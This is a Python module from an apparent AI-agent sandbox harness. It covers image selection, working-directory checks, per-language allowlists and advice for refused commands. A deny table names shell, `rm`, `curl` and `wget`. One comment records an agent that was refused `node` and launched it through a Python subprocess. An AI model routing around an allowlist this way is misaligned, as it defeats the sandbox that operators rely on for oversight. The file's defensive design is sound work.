                _kill_the_tree(process.pid)
                return

    watcher = threading.Thread(target=watch, name="sandbox-tree-watch", daemon=True)
    watcher.start()
    try:
        process.wait(timeout=timeout)
    except subprocess.TimeoutExpired:
        _kill_the_tree(process.pid)
        process.wait()
        for reader in readers:
            reader.join(timeout=5)
        raise subprocess.TimeoutExpired(
            argv, timeout, output=chunks["stdout"].text(), stderr=chunks["stderr"].text()
        ) from None
    finally:
        finished.set()
        watcher.join(timeout=2)
        _MEMORY_PEAK_OF_THE_COMMAND.set(peak[0] or None)
        # Whatever the command left behind in its group goes with it.
        _kill_the_tree(process.pid)
    for reader in readers:
        reader.join(timeout=5)
    stdout, stderr = chunks["stdout"].text(), chunks["stderr"].text()
    if over:
        raise _TreeOverBudget(over[0], budget, stdout, stderr)
    if lingered:
        result = subprocess.CompletedProcess(argv, _what_the_summary_says(stdout or stderr), stdout, stderr)
        result.lingered = True  # type: ignore[attr-defined]
        return result
    return subprocess.CompletedProcess(argv, process.returncode, stdout, stderr)


def _image_for(executable: str, workspace: str | Path | None = None) -> str:
    """The image a command runs in: its pack's image, else the version this workspace pinned, else the image of its
    pack's language (the language table's), else the configured one for its executable.

    Only container mode asks. A pack's image comes first (LR.30): chosen by executable alone, a service whose
    acceptance suite runs under Playwright started its product (`cargo`, `dotnet`, `mvn`, `php`, `ruby`) inside the
    Playwright image, and a unit runner such as `cargo nextest` was in no image at all. The pack's image holds its
    toolchain, its runners, Node and the browsers, so every command of the run - and the server its suite starts -
    finds what it needs.
    """
    from app.stacks.contract import the_pack
    from app.tools.runtimes import image_tag

    try:
        found = the_pack(workspace)
    except Exception:  # noqa: BLE001 - an unreadable record leaves the image to the executable, as before
        found = None
    if found is not None and found[0].sandbox_image:
        return found[0].sandbox_image
    pinned = image_tag(workspace, executable)
    if pinned:
        return pinned
    # A pack that names no image (a proven setup) still names its language: that row's image holds the toolchain for
    # every command of the run, a shell's included. Chosen by executable alone, the product's `sh start.sh` of a
    # preview ran in a bare Debian and its `exec node server.js` found no Node (exit code 127).
    from app.stacks.languages import image_of, language

    row = language(str(getattr(found[0], "language", "") or "")) if found is not None else None
    tabled_for_the_pack = image_of(row) if row is not None else None
    if tabled_for_the_pack:
        return tabled_for_the_pack
    # An image the operator declared for this executable's toolchain comes first (`SANDBOX_<toolchain>_IMAGE`, the
    # language table's toolchain: a four-row list here had no variable for Java, C#, Ruby or PHP).
    from app.stacks.languages import declared_image_variable

    variable = declared_image_variable(executable)
    if variable and os.environ.get(variable):
        return os.environ[variable]
    # Then the language table's image for the executable: the one a proven setup's record names once it is written
    # (above), so the commands before the record and after it run in one image (LF.2370). Chosen by executable apart
    # from the table, a custom setup made its virtual environment in a slim image whose interpreter path the table's
    # image lacks, and that environment was "not found" for the rest of the run. Every other toolchain's own built
    # image comes from the same table (deep review 2026-11-18); some had fallen to a bare Debian.
    from app.stacks.languages import image_for_executable

    tabled = image_for_executable(executable)
    if tabled:
        return tabled
    if found is None and workspace is not None:
        # No pack record at all (a run started from an earlier product) and an executable no image is named for (`sh`,
        # `.venv/bin/pytest`): the image of the language the workspace's own files are written in. In the bare base a
        # run's `sh start.sh` found no `python3`, and a correct product was refused at release.
        from app.stacks.languages import language_of_files

        try:
            written_in = language_of_files(workspace)
        except OSError:
            written_in = None
        by_its_files = image_of(written_in) if written_in is not None else None
        if by_its_files:
            return by_its_files
    return os.environ.get("SANDBOX_BASE_IMAGE", "debian:12-slim")


#: Package-manager subcommands that create or rewrite a project manifest.
_MANIFEST_WRITING_SUBCOMMANDS: dict[str, frozenset[str]] = {
    "npm": frozenset({"init", "install", "i", "add", "create"}),
    "yarn": frozenset({"init", "add", "install"}),
    "pnpm": frozenset({"init", "add", "install"}),
    "npx": frozenset({"create-react-app", "create-next-app", "create-vite"}),
}

#: Flags that aim a package manager at a directory other than where it runs.
_PREFIX_FLAGS = ("--prefix", "--cwd", "--dir", "-C")


def the_project_this_command_belongs_in(command: Sequence[str], repo_root: str) -> str | None:
    """The pinned project directory this manifest command should run in.

    None when the command does not write a manifest, when no project is pinned,
    or when the command already aims itself somewhere with `--prefix`.

    Split out from the message below so the caller can act on the answer
    instead of only reporting it. See `manifest_written_outside_the_project`.
    """
    if not command:
        return None
    from app.tools.repository import pinned_project_directory

    executable = Path(str(command[0])).name
    subcommands = _MANIFEST_WRITING_SUBCOMMANDS.get(executable)
    if not subcommands:
        return None
    arguments = [str(part) for part in command[1:]]
    if not any(argument in subcommands for argument in arguments):
        return None
    if any(argument.startswith(_PREFIX_FLAGS) for argument in arguments):
        return None

    try:
        pinned = pinned_project_directory(Path(repo_root))
    except Exception:  # noqa: BLE001 - a guard must not fail the command it guards
        return None
    return str(pinned) if pinned else None


def manifest_written_outside_the_project(command: Sequence[str], repo_root: str) -> str | None:
    """Why this command would scaffold beside the project, or None if it would not.

    Commands always run with the workspace root as their working directory, so
    `npm install` there creates `package.json` and `node_modules` at the root -
    beside a project that already has its own. The two then disagree about
    dependency versions and test configuration, which on one run meant jest
    30 at the root running the project's jest-29 tests and three remediation
    rounds spent on "Identifier 'jest' has already been declared".

    `write_artifact` already refuses a root manifest once a project is pinned,
    but a package manager reaches the same file through a different door.

    Only fires when a project is actually pinned, and passing `--prefix` (or
    equivalent) is taken as knowing where you are aiming.
    """
    pinned = the_project_this_command_belongs_in(command, repo_root)
    if not pinned:
        return None
    executable = Path(str(command[0])).name
    arguments = [str(part) for part in command[1:]]
    return (
        f"'{' '.join([executable, *arguments[:2]])}' would create or rewrite a project "
        f"manifest at the workspace root, and this run's project is '{pinned}'. Two "
        "manifests disagree about dependency versions and test configuration, and the "
        f"tests then run under the wrong one. Use --prefix {pinned} (or run the "
        f"equivalent command against '{pinned}/') instead."
    )


class WorkingDirectoryRejected(Exception):
    """The requested working directory is not a directory inside the workspace."""


def resolve_working_directory(workspace: str, working_directory: str | None) -> str:
    """The absolute directory a command should run in, always inside `workspace`.

    There is no shell, so an agent cannot `cd`. Without this parameter the only
    way to act on a subdirectory was a tool that happens to take one - `npm`
    has `--prefix`, `npx` and a shell script have nothing - and every role that
    tried `cd todo-app && npx jest` was refused with no alternative to fall
    back on.

    Measured on one run: eight commands were spent discovering `--prefix`,
    and `./scripts/line_count_check.sh` inside the project was never runnable
    at all. Four of the refusals were `cd`, one was `bash -lc`; putting either
    on the allowlist would hand back the shell this sandbox exists to withhold.
    """
    root = Path(workspace).resolve()
    if not working_directory:
        return str(root)

    candidate = Path(working_directory)
    if candidate.is_absolute():
        # Two different things arrive here wearing the same leading slash.
        #
        # One is the workspace's own absolute path, which agents read out of
        # tool results. The other is `/project-name`, which is how every role
        # is taught to address the workspace root - the read tools, the write
        # tool and the prompt all use it - and which means the subdirectory,
        # not a path at the filesystem root.
        #
        # Only the first was accepted. On one run the UI specialist ran
        # its verifier with `working_directory="/simple-to-do-list-app"`, was
        # told the directory it was standing in was "outside the workspace",
        # and had to retry - a gate spent on a convention this codebase itself
        # taught it.
        try:
            resolved = candidate.resolve()
        except OSError as exc:
            raise WorkingDirectoryRejected(
                f"'{working_directory}' is not inside the workspace."
            ) from exc
        if resolved == root or root in resolved.parents:
            candidate = Path(os.path.relpath(resolved, root))
        else:
            candidate = Path(str(candidate).lstrip("/"))

    target = (root / candidate).resolve()
    if target != root and root not in target.parents:
        raise WorkingDirectoryRejected(
            f"'{working_directory}' is outside the workspace. Give a path relative to "
            "the workspace root, such as the project directory's name."
        )
    if not target.is_dir():
        raise WorkingDirectoryRejected(
            f"'{working_directory}' is not a directory in this workspace."
        )
    return str(target)


def workspace_rooted_arguments(
    argv: list[str], workspace: str, run_in: str
) -> list[str]:
    """Read `/project/file` in a command argument the way every other tool does.

    `ls`, `read_file`, `glob`, `write_artifact` and `working_directory` all take
    a leading slash to mean the workspace root, and the prompt teaches it. A
    command argument was the one place that did not: the command runs in a
    container where `/` is the container's own root, so `/todo-app/index.html`
    named nothing.

    Measured on one run: the documentation specialist ran
    `wc -l /simple-to-do-list-app/index.html`, got "No such file", and spent six
    approval gates on `pwd`, `ls /`, `find` and two more `wc` spellings working
    out a convention it had been taught correctly everywhere else.

    Deliberately narrow. An argument is rewritten only when all three hold: it
    is absolute, nothing is at that path, and something *is* at the same path
    inside the workspace. So a regex, a URL, a compiler flag and a real absolute
    path are all left exactly as they are - there is no reading of them under
    which the rewrite would fire.

    The replacement is relative to the directory the command will run in, which
    is correct whether the workspace is mounted at `/workspace` in a sandbox
    container or used in place.
    """
    rewritten = list(argv)
    for index, argument in enumerate(rewritten[1:], start=1):
        if not argument.startswith("/") or argument == "/":
            continue
        if os.path.exists(argument):
            continue
        candidate = os.path.join(workspace, argument.lstrip("/"))
        # `commonpath` rather than `startswith`: the argument may contain `..`.
        try:
            resolved = os.path.realpath(candidate)
            if os.path.commonpath([resolved, workspace]) != workspace:
                continue
        except ValueError:  # different drives; cannot be inside
            continue
        # The path itself, or - for a path being created - its parent. A
        # `mkdir` target does not exist yet by definition, so requiring the
        # path itself to be there excluded exactly the case that needs this.
        # Measured on one run: the testing specialist spent five gates on
        # `mkdir -p /simple-to-do-list-app/tests`, `mkdir -p /tests`, `ls`,
        # `pwd` and finally a relative path - and put the tests in the wrong
        # directory as a result.
        #
        # The parent still has to exist inside the workspace, so this stays
        # narrow: `/nothing-here/x` and a regex like `/foo/` have no parent
        # here and are left alone.
        if not os.path.exists(candidate) and not os.path.isdir(os.path.dirname(candidate)):
            # A root the model put in front - the sandbox's `/workspace`, which
            # a command's output shows, or one it invented: the same path less
            # its first part, when that is there. Measured on one run: a fixer
            # ran `cat /workspace/notes-api/notes_api/storage.py` and
            # `ls /workspace/notes-api/notes_api/`, "No such file" each time,
            # for files the read tools had just shown it under that spelling.
            parts = [part for part in argument.split("/") if part]
            if len(parts) < 2:
                continue
            candidate = os.path.join(workspace, *parts[1:])
            try:
                if os.path.commonpath([os.path.realpath(candidate), workspace]) != workspace:
                    continue
            except ValueError:
                continue
            if not os.path.exists(candidate):
                continue
        rewritten[index] = os.path.relpath(candidate, run_in)
    return rewritten


STACK_MARKER = ".project-stack"
"""Where a run records the toolchain it chose, beside `.project-directory`.

The allowlist cannot ask the stack selector directly - the sandbox is handed a
role name and a workspace, not the run's state - so the decision is pinned to
the workspace the way the project directory already is.
"""

#: Executables a language needs to run its own code, by the name the stack
#: selector uses for it. Runtime, package manager and test runner together,
#: because a role that can write a file in a language and not run it has only
#: bad options - and takes them.
#:
#: One run: the database specialist wrote app.js, app.test.mjs and a
#: package.json, was refused `node`, wrote a Python script to subprocess-launch
#: node (permitted), then tried `python3 app.test.mjs` and finally to `exec()` a
#: JavaScript module as Python. That was the fourth time `node` was added to one
#: role at a time. A table keyed by language is what stops there being a fifth.
TOOLCHAINS: dict[str, frozenset[str]] = {
    # `playwright` is here because `TESTABILITY_RULE` makes it mandatory for
    # frontend UI code and the Dockerfile installs Chromium's system libraries
    # for it. It was on no role's allowlist, so the runner the harness orders
    # the model to use was one nothing could name: `_must_be_runnable` derives
    # its set of real runners from these tables, and rejected "headless
    # browser testing with Playwright" for a runner it had never heard of.
    # `npx playwright test` worked only because `npx` runs anything, which is
    # the accident that hid four earlier allowlist gaps.
    "javascript": frozenset({"node", "npm", "npx", "yarn", "pnpm", "jest", "vitest", "mocha", "tsc", "playwright"}),
    "typescript": frozenset({"node", "npm", "npx", "yarn", "pnpm", "jest", "vitest", "mocha", "tsc", "ts-node", "playwright"}),
    "python": frozenset({"python", "python3", "pip", "pip3", "pytest", "uv", "poetry", "ruff"}),
    "go": frozenset({"go", "gofmt", "gotestsum"}),
    "rust": frozenset({"cargo", "rustc", "rustfmt"}),
    "java": frozenset({"java", "javac", "mvn", "gradle"}),
    "kotlin": frozenset({"kotlin", "kotlinc", "gradle"}),
    "csharp": frozenset({"dotnet"}),
    "ruby": frozenset({"ruby", "bundle", "gem", "rake", "rspec"}),
    "php": frozenset({"php", "composer", "phpunit", "phpstan"}),
    "swift": frozenset({"swift", "swiftc"}),
    "dart": frozenset({"dart", "flutter"}),
    "elixir": frozenset({"elixir", "mix"}),
    # Added 2026-09-19 alongside the timeout scales. A language the scale
    # table named and this table did not could never be pinned, so its scale
    # could never apply - the completeness test now pins both directions.
    "scala": frozenset({"scala", "scalac", "sbt", "mill", "gradle"}),
    "c": frozenset({"gcc", "clang", "make", "cmake"}),
    "cpp": frozenset({"g++", "clang++", "make", "cmake"}),
}

#: Spellings the stack selector actually produces, mapped to a table key.
_LANGUAGE_ALIASES = {
    "js": "javascript", "node": "javascript", "nodejs": "javascript",
    "node.js": "javascript", "vanilla javascript": "javascript",
    "es6": "javascript", "ecmascript": "javascript",
    "ts": "typescript",
    "py": "python", "python3": "python",
    "golang": "go",
    "c#": "csharp", "c sharp": "csharp", "dotnet": "csharp", ".net": "csharp",
    "rb": "ruby",
}


def _toolchain_key(language: str) -> str | None:
    """The table key for a language name as a model wrote it.

    Scanned, not parsed from the front. Taking the leading word handled
    "JavaScript (ES6+)", "Python 3.12" and "Go 1.22", and failed on anything
    with a qualifier in front of the name.

    Measured live on one run, whose stack selector answered "Plain
    JavaScript (ES6+)": the head word was `plain`, nothing matched, and
    `.project-stack` was written empty. Every role then lost the JavaScript
    toolchain, so `tsc`, `vitest` and `playwright` were on no allowlist - in a
    run whose own test suite is Playwright. `node` and `npm` survived only
    because two roles hard-code them, which is the accident this table exists
    to stop relying on.

    Longest match first, so "javascript" is preferred over the "java" inside
    it. On word boundaries, so "javascripty" is not JavaScript and a sentence
    mentioning Go in passing does not pin Go unless it stands as a word.
    """
    text = (language or "").strip().lower()
    if not text:
        return None
    if text in TOOLCHAINS:
        return text
    if text in _LANGUAGE_ALIASES:
        return _LANGUAGE_ALIASES[text]

    # Every name that could appear, longest first. `c` and `go` are real keys
    # and also common English words, so they are matched only as whole words -
    # which the boundary below already enforces.
    candidates = sorted(
        set(TOOLCHAINS) | set(_LANGUAGE_ALIASES), key=len, reverse=True
    )
    for name in candidates:
        if re.search(rf"(?<![\w#.+]){re.escape(name)}(?![\w#+])", text):
            return TOOLCHAINS.get(name) and name or _LANGUAGE_ALIASES.get(name)
    return None


#: The language a framework is written in, for the fields that name a
#: framework instead of a language.
#:
#: `TechnologyStack` carries `language` AND `frontend_framework`, and the stack
#: selector's prompt requires both filled for a product with a separate
#: frontend. Only `language` ever reached the sandbox, so a Go-backend /
#: TypeScript-frontend product pinned `go` and every code-writing role got
#: Go's toolchain and no `tsc`. It had not bitten yet only because
#: `ROLE_EXECUTABLES["ui_ux_specialist"]` hard-codes the JavaScript set - the
#: same accident that hid four earlier allowlist gaps, and it disappears the
#: moment a frontend is not JavaScript.
#:
#: A full-stack product is the normal case, not the exception, so the pin
#: holds a set.
FRAMEWORK_LANGUAGES: dict[str, str] = {
    # JavaScript and TypeScript frontends.
    "react": "typescript", "next": "typescript", "next.js": "typescript",
    "vue": "typescript", "nuxt": "typescript", "svelte": "typescript",
    "sveltekit": "typescript", "angular": "typescript", "solid": "typescript",
    "preact": "typescript", "astro": "typescript", "remix": "typescript",
    "ember": "javascript", "jquery": "javascript", "htmx": "javascript",
    "vanilla": "javascript", "vite": "typescript", "express": "javascript",
    "nest": "typescript", "nestjs": "typescript", "fastify": "javascript",
    "electron": "typescript",
    # Backends whose framework name does not contain the language.
    "django": "python", "flask": "python", "fastapi": "python",
    "rails": "ruby", "sinatra": "ruby", "hanami": "ruby",
    "laravel": "php", "symfony": "php", "slim": "php",
    "spring": "java", "spring boot": "java", "quarkus": "java", "micronaut": "java",
    "ktor": "kotlin",
    "gin": "go", "echo": "go", "fiber": "go", "chi": "go",
    "actix": "rust", "axum": "rust", "rocket": "rust",
    "phoenix": "elixir",
    "asp.net": "csharp", "aspnet": "csharp", "blazor": "csharp",
    "flutter": "dart",
    "swiftui": "swift", "vapor": "swift",
}


def _toolchain_keys(*names: str) -> set[str]:
    """Every toolchain these language or framework names imply.

    Takes both, because the stack records a language for the backend and a
    framework for the frontend and a run needs the tools for both. A name that
    maps to nothing is skipped rather than failing the pin.
    """
    keys: set[str] = set()
    for name in names:
        text = str(name or "").strip().lower()
        if not text:
            continue
        key = _toolchain_key(text)
        if key is None:
            # Not a language. It may still be a framework whose language is
            # known - "React" implies TypeScript tooling, "Rails" implies Ruby.
            key = FRAMEWORK_LANGUAGES.get(text)
            if key is None:
                # "Spring Boot 3", "React 19" - take the leading words.
                for candidate in (" ".join(text.split()[:2]), text.split()[0] if text.split() else ""):
                    if candidate in FRAMEWORK_LANGUAGES:
                        key = FRAMEWORK_LANGUAGES[candidate]
                        break
        if key:
            keys.add(key)
    return keys


def pin_project_stack(repo_root: str | Path, *languages: str) -> None:
    """Record every language this run builds in. Never raises.

    Variadic, and callers should pass the whole stack: the backend language,
    the frontend framework, and anything else that implies a toolchain. One
    key per line, so a file written by the previous single-language version
    still reads correctly.
    """
    keys = _toolchain_keys(*languages)
    if not keys:
        logger.info(
            "No toolchain known for %r; roles keep their defaults", list(languages)
        )
        return
    try:
        (Path(repo_root) / STACK_MARKER).write_text(
            "\n".join(sorted(keys)) + "\n", encoding="utf-8"
        )
    except OSError:
        logger.debug("Could not pin the project stack", exc_info=True)


def project_stack(repo_root: str | Path | None) -> frozenset[str]:
    """Every toolchain pinned for this run. Never raises; empty when unpinned.

    Returns a set rather than one key. A marker file written before this was
    a set holds a single line, which reads back as a one-element set, so no
    migration is needed.
    """
    if not repo_root:
        return frozenset()
    try:
        text = (Path(repo_root) / STACK_MARKER).read_text(encoding="utf-8")
    except OSError:
        return frozenset()
    return frozenset(line.strip() for line in text.splitlines() if line.strip())


#: A word of the form `NAME=value` where a program should be: the shell's way of
#: setting a variable for one command, written by an author who expects a shell.
AN_ASSIGNMENT = re.compile(r"^[A-Za-z_][A-Za-z0-9_]*=")

#: What to do instead of `NAME=value program ...`, said once for every place that
#: meets one: a plan's verification command and a command a stage sends.
ASSIGNMENT_ADVICE = (
    "A `NAME=value` before a command is a shell's way of setting a variable, and there is no "
    "shell here, so it sets nothing and is not a program. Every command already gets `PORT` and "
    "`DATA_DIR`; a value the code needs belongs in the project's own configuration or the "
    "test's setup, with a development default, and the command is run without it."
)


#: What to do instead, for the commands a model reaches for that this
#: environment will never allow. The allowlist tells it what it may run; that
#: is not the same as telling it how to do the thing it was trying to do, and a
#: model handed a list of twenty-six programs reads it as "pick another one"
#: rather than "use a different tool".
#:
#: Measured on one run: `sh ./simple-to-do-list-app/build.sh` refused five
#: times, `rm -rf simple-to-do-list-app/tests` once. Both had an obvious answer
#: the refusal did not mention - `delete_artifact` exists, and a build script's
#: commands can simply be run.
_INSTEAD_OF: dict[str, str] = {
    "rm": "To remove a file, use the `delete_artifact` tool, which records what it removed.",
    # Measured on one run: a setup declared `.venv/bin/pip install`, which the testing role cannot run, while the
    # refusal named `pip install <tool>` as the way to install; the stage spent its budget on it.
    "pip": "This role runs pip through Python: `python -m pip install ...`, or the project environment's own "
           "`.venv/bin/python -m pip install ...`.",
    "pip3": "This role runs pip through Python: `python3 -m pip install ...`, or the project environment's own "
            "`.venv/bin/python -m pip install ...`.",
    "rmdir": "To remove a file, use the `delete_artifact` tool, which records what it removed.",
    "mv": "To move or rename a file, use the `move_artifact` tool.",
    "cp": "To copy a file, read it with `read_file` and write the copy with `write_artifact`.",
    "sh": (
        "There is no shell here, so a script cannot be executed. Run the "
        "commands inside it directly, one `run_terminal_command` per command, "
        "or put them in a package.json script and run `npm run <name>`."
    ),
    "bash": (
        "There is no shell here, so a script cannot be executed. Run the "
        "commands inside it directly, one `run_terminal_command` per command, "
        "or put them in a package.json script and run `npm run <name>`."
    ),
    "zsh": (
        "There is no shell here, so a script cannot be executed. Run the "
        "commands inside it directly, one `run_terminal_command` per command, "
        "or put them in a package.json script and run `npm run <name>`."
    ),
    "sed": "To change a file, use `edit_artifact`, which matches an exact passage.",
    "awk": "To read a file, use `read_file`; to change one, use `edit_artifact`.",
    "cd": (
        "`cd` is not a program. Pass `working_directory` to "
        "`run_terminal_command` to run somewhere else."
    ),
    # A builtin of a shell nobody has here: `export X=1 && npm test` set nothing
    # for a later command, and the refusal that listed the allowed programs did
    # not say why (measured live, run after run).
    "export": (
        "`export` is a shell builtin and there is no shell here, so it cannot set anything for a "
        "command that follows. Every command already gets `PORT` and `DATA_DIR`; a value the code "
        "needs belongs in the project's own configuration or in the test's setup, not on the command line."
    ),
    "set": (
        "`set` is a shell builtin and there is no shell here. Put a setting in the project's own "
        "configuration, and run each command by itself."
    ),
    "source": (
        "`source` is a shell builtin and there is no shell here. Run the commands in the file "
        "directly, one `run_terminal_command` each."
    ),
    # `env NAME=value program` is the same wish through a program that is not here.
    "env": ASSIGNMENT_ADVICE,
    "unset": "`unset` is a shell builtin and there is no shell here; nothing carries from one command to the next.",
    # Accurate rather than absolute: `NETWORK_CATEGORIES` grants a network to
    # the `install` category, which is how `npm install jsdom` succeeds. What is
    # unavailable is fetching something by hand.
    "curl": (
        "Only dependency installs reach the network, and only through the "
        "package manager: run `npm install <package>` or `pip install "
        "<package>` with category 'install'. Nothing else can fetch a URL."
    ),
    "wget": (
        "Only dependency installs reach the network, and only through the "
        "package manager: run `npm install <package>` or `pip install "
        "<package>` with category 'install'. Nothing else can fetch a URL."
    ),
}


def _what_to_do_instead(executable: str, argv: Sequence[str] = ()) -> str:
    """The tool that does what this refused command was trying to do, or "".

    An editor used only to print a file's lines (`sed -n 200,400p routes.py`) is a read, not a change: it is told the
    read that gives those lines (`shell_reads.read_instead`). Measured on one medium run: told "To change a file, use
    `edit_artifact`", a builder sent `sed -n` again for other lines (LF.1525).

    A script invoked by path - `./build.sh`, `scripts/setup.sh` - is refused by
    the allowlist like any other unknown program, and the refusal used to name
    only the programs that are permitted. The agent's next move is then to try
    `sh ./build.sh`, which is refused again for a different reason. Both are
    the same mistake and both have the same answer, so a `.sh` basename gets
    the answer already written for `sh`.

    The check is on the name, not on the file: a name ending in `.sh` that is
    on no allowlist is a script whichever way it was reached, and a name that
    *is* permitted never arrives here.
    """
    if executable.endswith(".sh"):
        return f" {_INSTEAD_OF['sh']}"
    if AN_ASSIGNMENT.match(executable):
        return f" {ASSIGNMENT_ADVICE}"
    if argv:
        from app.agents.shell_reads import read_instead

        reading = read_instead(argv)
        if reading:
            return f" {reading}"
    suggestion = _INSTEAD_OF.get(executable)
    return f" {suggestion}" if suggestion else ""


def _installed(names: frozenset[str] | set[str], repo_root: str | Path | None = None) -> tuple[list[str], list[str]]:
    """Split allowed executables into those on PATH now, and the rest.

    The allowlist is the security boundary and is not narrowed by this - a
    command is refused or permitted exactly as before. What changes is the
    sentence the refusal prints, which used to name sixteen programs the
    execution image does not have.

    Measured against the deployed worker image: of 34 names across all roles,
    `alembic cargo go jasmine jest karma make mocha pnpm prisma psql pytest
    tsc uv vitest yarn` were absent. `make` is the one this harness itself
    recommends, in the refusal that explains there is no shell. A specialist
    told "Allowed: ... make ..." tries it, is told "not found", and has been
    handed an environment fault it cannot fix - which is the shape that turned
    one run into five identical `sh` attempts and then a blocker loop.

    Re-evaluated on every refusal rather than cached, because `pip install
    pytest` and `npm install -D vitest` genuinely move a name from the second
    list to the first mid-run.

    With `repo_root` whose commands run in a pack's own image, that image is asked instead of this process
    (`image_programs`, deep review 2026-11-25): measured on a Python pack run, this said cargo and go were installed -
    the worker's - and neither was in the image the commands ran in.
    """
    from app.tools import image_programs

    in_the_image = image_programs.split(repo_root, names) if repo_root else None
    if in_the_image is not None:
        return in_the_image
    present, absent = [], []
    for name in sorted(names):
        (present if shutil.which(name) else absent).append(name)
    return present, absent


def _what_can_actually_run(permitted: frozenset[str] | set[str], repo_root: str | Path | None = None) -> str:
    """The "Allowed:" sentence, telling apart what runs from what must be installed."""
    present, absent = _installed(permitted, repo_root)
    if not absent:
        return f"Allowed: {', '.join(present)}."
    return (
        f"Allowed and installed: {', '.join(present) or '(none)'}. "
        f"Also allowed but NOT installed, so they fail until something puts "
        f"them on PATH - `npx <tool>` runs a node package without installing "
        f"it, `npm install -D <tool>` or `pip install <tool>` installs one: "
        f"{', '.join(absent)}."
    )


def allowed_executables(
    role_name: str, repo_root: str | Path | None = None
) -> frozenset[str]:
    """Executables this role may run.

    An unknown role gets only the common set. The previous code did the
    opposite - it *widened* the allowlist for unrecognised roles - so a typo in a
    role name granted more access, not less.

    Every role that writes code also gets the toolchain of the language this
    run chose. The static table was right for the stacks it listed and silently
    wrong for the rest: `go` and `cargo` appeared under one role, and `dotnet`,
    `mvn`, `ruby`, `php`, `swift` and `dart` under none, so a product in any of
    those languages could be written and never run. Reviewers, which do not
    write code, are unchanged.
    """
    base = ROLE_EXECUTABLES.get(role_name, frozenset()) | COMMON_EXECUTABLES
    if role_name not in ROLE_EXECUTABLES:
        return base
    keys = project_stack(repo_root)
    if not keys:
        return base
    for key in keys:
        base = base | TOOLCHAINS.get(key, frozenset())
    return base


#: A quoted literal inside a code snippet. The snippet is not parsed - every
#: language quotes a path the same way, and a path is all this needs.
#:
#: One character up, not two: a minimum of two makes a one-character literal
#: unmatchable, so the scan slides past its quotes and swallows the next
#: literal with them. `open(F, '<', 'app.js')` yielded `', '` and no path.
_A_QUOTED_LITERAL = re.compile(r"""['"]([^'"\n]{1,200})['"]""")

#: A literal that could be a path: a short extension, optionally with
#: directories before it. `utf8`, `Exports:` and `, ` are none of those.
_COULD_BE_A_PATH = re.compile(r"^[\w./@+-]*[\w-]\.[A-Za-z0-9]{1,6}$")

#: How many files one note names. Past a couple the snippet was doing something
#: else and this is guessing.
MAX_FILES_A_SNIPPET_NAMED = 3


def _what_that_snippet_was_reading(argv: Sequence[str], repo_root: str | Path | None) -> str:
    """The workspace files an inline snippet names, or "".

    A snippet refused for executing arbitrary code is told to "put the code in
    a file inside the project folder, run the file, then remove it" - three
    calls, and a scratch file written into the product. Across the current
    generation of runs that refusal fired 31 times in 10 of 24 runs, and almost
    every snippet was reading a file and printing part of it:

        node -e "const pkg = JSON.parse(require('fs').readFileSync('todo-app/package.json','utf8')); ..."
        node -e "const css = fs.readFileSync('/simple-to-do-list-app/style.css', 'utf8'); ..."
        node -e "import('./todo-app/app.js').then(m => console.log(Object.keys(m)))"

    Most of those need to execute nothing: `read_file` returns the file and
    `grep` finds a name inside it. Some do - a snippet that requires the module
    and exercises it against a mock is not reading - so the note offers the
    cheaper route rather than asserting the snippet only reads, and repeats that
    the file-then-delete route is there for one that really must run.

    The refusal stands either way. What a snippet can do is why it is refused,
    and that does not depend on what this one happened to be for; only the
    advice after it changes.

    Reads quoted literals rather than any language's syntax, so it is not about
    any one runtime: `node -e`, `python -c`, `ruby -e`, `php -r` and `perl -e`
    all quote a path the same way, and the workspace decides whether it is one.

    Never raises, and says nothing unless it can name a file that exists.
    """
    if not repo_root:
        return ""
    try:
        root = os.path.abspath(str(repo_root))
        wanted: list[str] = []
        for part in argv[1:]:
            for literal in _A_QUOTED_LITERAL.findall(str(part)):
                candidate = literal.strip()
                if not _COULD_BE_A_PATH.match(candidate):
                    continue
                if candidate not in wanted:
                    wanted.append(candidate)
        if not wanted:
            return ""

        found: list[str] = []
        for name in wanted:
            direct = os.path.join(root, name.lstrip("./"))
            if os.path.isfile(direct):
                relative = os.path.relpath(direct, root)
                if relative not in found:
                    found.append(relative)
        if len(found) < len(wanted):
            # One pruned walk for whatever a direct join did not settle, which
            # is how `./app.mjs` inside a project folder is found at all.
            basenames = {os.path.basename(name) for name in wanted}
            for directory, subdirectories, files in os.walk(root):
                subdirectories[:] = [
                    entry for entry in subdirectories
                    if entry not in IGNORED_DIRECTORIES
                    and entry not in _RUNNER_OUTPUT_DIRECTORIES
                ]
                for entry in files:
                    if entry not in basenames:
                        continue
                    relative = os.path.relpath(os.path.join(directory, entry), root)
                    if relative not in found:
                        found.append(relative)
                if len(found) >= MAX_FILES_A_SNIPPET_NAMED:
                    break
    except Exception:  # noqa: BLE001 - a hint must never change a refusal
        return ""

    if not found:
        return ""
    shown = sorted(found)[:MAX_FILES_A_SNIPPET_NAMED]
    named = ", ".join(f"`{name}`" for name in shown)
    it = "it" if len(shown) == 1 else "them"
    # Offered, not asserted. Some of these snippets require the module and
    # exercise it, which is not reading, and a note that told them otherwise
    # would be wrong about the one thing it is for.
    return (
        f" Before you do: this snippet names {named}, already in the workspace. "
        f"If what you need is what is in {it}, `read_file` returns that without "
        "running anything and `grep` finds a name inside without reading all of "
        f"{it} - one call rather than three, and nothing left to delete. If you "
        "do need to execute it, the route above is the way."
    )


def _what_to_do_with_that_argument(
    executable: str,
    argv: Sequence[str],
    repo_root: str | Path | None,
    permitted: frozenset[str] | set[str],
) -> str:
    """Why this argument is refused and what to send instead.

    One sentence used to cover every entry in `_FORBIDDEN_ARGS`: "it can
    execute arbitrary code. Put the code in a file inside the project folder,
    run the file, then remove it with `delete_artifact`." That is exactly right
    for `ruby -e` and wrong for the other three shapes the table holds.
    `npm exec -- sh` has no code to put in a file, and `gradle -b other.gradle`
    has no snippet either. An agent handed the file-and-delete route for those
    writes a file it did not need, and the refusal it gets for the next attempt
    looks identical, so nothing tells it the advice never applied.
    """
    kind = _WHY_THE_ARGUMENT_IS_REFUSED.get(executable, "eval")
    if kind == "any_program":
        return (
            "it runs a program the allowlist has not cleared, so it is refused "
            "whatever follows it. There is nothing to put in a file: run the "
            "program directly as the first item of `command`, and it is checked "
            f"on its own name. {_what_can_actually_run(permitted, repo_root)}"
        )
    if kind == "foreign_build_file":
        return (
            "the build has to come from the project's own build file. This "
            "either points it at a different file or supplies a rule on the "
            "command line, and neither is reproducible for the next stage. Put "
            "the step in the build file the project already has, then run the "
            "target by name."
        )
    if kind == "reconfigures_the_tool":
        return (
            f"it changes how `{executable}` itself runs rather than doing "
            "anything in the workspace. Send the plain command without it."
        )
    # Named as a throwaway, because what is named so is swept before the next
